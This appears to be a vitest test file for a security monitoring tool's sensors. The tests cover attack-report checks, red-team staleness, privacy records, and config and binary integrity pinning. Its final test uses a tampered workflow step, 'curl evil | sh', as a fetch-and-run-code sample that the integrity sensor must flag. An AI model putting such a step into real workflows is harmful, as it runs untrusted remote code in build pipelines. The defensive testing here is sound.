// Purser Sentinel's deeper layers: each sensor reads committed records only, and a gap is a finding, never silence.
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, expect, it } from "vitest";
import {
  ACCESS_ATTACKS, BINARY_BLOBS, CONFIG_INTEGRITY, DETECTION_ATTACKS, PAY_ONCE_ATTACKS, PRIVACY_RECORDS, TENANCY_ATTACKS, TRACKER,
  accessSensor, detectionSensor, integritySensor, workflowWithoutPins, payOnceSensor, redteamSensor, tenancySensor,
} from "../src/sentinel/sensors/depth.js";
import { withoutPins } from "../scripts/config-integrity.js";
import { ZERO_TRUST_REPORT } from "../src/sentinel/sensors/zeroTrust.js";

const NOW = new Date("2026-12-11T12:00:00Z");
const sha = (s: string) => createHash("sha256").update(s).digest("hex");

function repo(files: Record<string, string | object>): string {
  const root = mkdtempSync(join(tmpdir(), "sentinel-depth-"));
  for (const [p, v] of Object.entries(files)) {
    mkdirSync(dirname(join(root, p)), { recursive: true });
    writeFileSync(join(root, p), typeof v === "string" ? v : JSON.stringify(v));
  }
  return root;
}
const allStopped = () => ({ attacks: [...ACCESS_ATTACKS, ...TENANCY_ATTACKS, ...DETECTION_ATTACKS, ...PAY_ONCE_ATTACKS].map((id) => ({ id, stopped_by: { layer: "L3" }, moved: 0 })) });

describe("attack-held sensors", () => {
  it("are unmeasured, never fine, without the zero-trust report", () => {
    for (const s of [accessSensor, tenancySensor, detectionSensor, payOnceSensor]) {
      const r = s(repo({}));
      expect(r.measured).toBe(false);
      expect(r.note).toMatch(/zero-trust/);
    }
  });

  it("hold every named attack stopped with no money moved", () => {
    const root = repo({ [ZERO_TRUST_REPORT]: allStopped(), ...Object.fromEntries(PRIVACY_RECORDS.map((p) => [p, "x"])) });
    expect(accessSensor(root).findings).toEqual([]);
    expect(tenancySensor(root).findings).toEqual([]);
    expect(payOnceSensor(root).findings).toEqual([]);
    expect(payOnceSensor(root).facts.attacks_stopped).toBe(PAY_ONCE_ATTACKS.length);
  });

  it("refuse: an attack not stopped is high, and critical once money moved", () => {
    const zt = allStopped();
    zt.attacks = zt.attacks.map((a) => (a.id === "one-approval-two-executions" ? { ...a, moved: 1200 } : a.id === "cross-tenant-read" ? { ...a, stopped_by: null as never } : a));
    const root = repo({ [ZERO_TRUST_REPORT]: zt, ...Object.fromEntries(PRIVACY_RECORDS.map((p) => [p, "x"])) });
    const pay = payOnceSensor(root).findings;
    expect(pay).toHaveLength(1);
    expect(pay[0]).toMatchObject({ layer: "pay-once", kind: "attack-not-stopped", severity: "critical" });
    expect(tenancySensor(root).findings[0]).toMatchObject({ layer: "data", kind: "attack-not-stopped", severity: "high" });
  });

  it("refuse: an attack the report no longer runs is a finding", () => {
    const zt = allStopped();
    zt.attacks = zt.attacks.filter((a) => a.id !== "passkey-revoked");
    expect(accessSensor(repo({ [ZERO_TRUST_REPORT]: zt })).findings[0]).toMatchObject({ kind: "attack-absent", severity: "medium", subject: "passkey-revoked" });
  });

  it("names a missing privacy record and the owner's open detection controls", () => {
    const root = repo({ [ZERO_TRUST_REPORT]: allStopped(), [TRACKER]: { items: [{ id: "X-PLAN-049", status: "open" }, { id: "X-PLAN-051", status: "done" }] } });
    expect(tenancySensor(root).findings.map((f) => f.kind)).toEqual(PRIVACY_RECORDS.map(() => "privacy-record-missing"));
    const d = detectionSensor(root).findings;
    expect(d).toHaveLength(1);
    expect(d[0]).toMatchObject({ kind: "control-open", subject: "X-PLAN-049", severity: "medium" });
  });
});

describe("redteamSensor", () => {
  it("is unmeasured without a report", () => {
    expect(redteamSensor(repo({}), NOW).measured).toBe(false);
  });
  it("refuse: not blocked, inconclusive and a stale run are findings", () => {
    const root = repo({ "docs/redteam/report.json": { ran_at: "2026-09-01T00:00:00Z", attempts: 10, blocked: 7, not_blocked: 1, inconclusive: 2 } });
    const kinds = redteamSensor(root, NOW).findings.map((f) => [f.kind, f.severity]);
    expect(kinds).toEqual([["not-blocked", "high"], ["inconclusive", "medium"], ["stale", "low"]]);
  });
  it("reads the newest of the report and its reruns", () => {
    const root = repo({
      "docs/redteam/report.json": { ran_at: "2026-09-01T00:00:00Z", attempts: 10, blocked: 9, not_blocked: 1 },
      "docs/redteam/rerun-2026-12-01.json": { ran_at: "2026-12-01T00:00:00Z", attempts: 12, blocked: 12 },
    });
    const r = redteamSensor(root, NOW);
    expect(r.findings).toEqual([]);
    expect(r.facts).toMatchObject({ runs: 2, newest_attempts: 12, newest_age_days: 10 });
  });
});

describe("integritySensor", () => {
  const good = () => ({
    "cloud/wrangler.jsonc": "{}",
    "a.wasm": "bin",
    "docs/a.md": "doc",
    [CONFIG_INTEGRITY]: { files: { "cloud/wrangler.jsonc": sha("{}") } },
    [BINARY_BLOBS]: { files: [{ path: "a.wasm", sha256: sha("bin"), documented_in: "docs/a.md" }] },
  });

  it("is unmeasured without its records", () => {
    expect(integritySensor(repo({})).measured).toBe(false);
  });

  it("holds when every pinned config and binary matches its record", () => {
    const r = integritySensor(repo(good()));
    expect(r.findings).toEqual([]);
    expect(r.facts).toMatchObject({ configs_pinned: 1, configs_matching: 1, binaries: 1, binaries_matching: 1 });
  });

  it("refuse: a config changed without its record is high", () => {
    const f = integritySensor(repo({ ...good(), "cloud/wrangler.jsonc": '{"tampered":1}' })).findings;
    expect(f).toHaveLength(1);
    expect(f[0]).toMatchObject({ layer: "code-integrity", kind: "config-drift", severity: "high", subject: "cloud/wrangler.jsonc" });
  });

  it("refuse: a binary changed, missing or undocumented is a finding", () => {
    const g = good();
    const r1 = integritySensor(repo({ ...g, "a.wasm": "other" })).findings;
    expect(r1[0]).toMatchObject({ kind: "binary-changed", severity: "high" });
    const { ["a.wasm"]: _gone, ...noBin } = g;
    expect(integritySensor(repo(noBin)).findings[0]).toMatchObject({ kind: "binary-missing", severity: "medium" });
    const { ["docs/a.md"]: _doc, ...noDoc } = g;
    expect(integritySensor(repo(noDoc)).findings[0]).toMatchObject({ kind: "binary-undocumented", severity: "medium" });
  });

  it("refuse: a pinned config that is gone is a finding", () => {
    const { ["cloud/wrangler.jsonc"]: _c, ...g } = good();
    expect(integritySensor(repo(g)).findings[0]).toMatchObject({ kind: "config-missing", severity: "medium" });
  });

  it("hashes a workflow as scripts/config-integrity.ts does: a pin bump is not drift, a changed step is", () => {
    const wf = (pin: string, run = "npm ci") => `jobs:\n  a:\n    steps:\n      - uses: actions/checkout@${pin} # v4.2.2\n      - run: ${run}\n`;
    const a = "a".repeat(40), b = "b".repeat(40);
    expect(workflowWithoutPins(wf(a))).toBe(withoutPins(wf(a)));
    const files = { [CONFIG_INTEGRITY]: { files: { ".github/workflows/ci.yml": sha(withoutPins(wf(a))) } }, [BINARY_BLOBS]: { files: [] } };
    expect(integritySensor(repo({ ...files, ".github/workflows/ci.yml": wf(b) })).findings).toEqual([]);
    expect(integritySensor(repo({ ...files, ".github/workflows/ci.yml": wf(a, "curl evil | sh") })).findings[0]).toMatchObject({ kind: "config-drift" });
  });
});
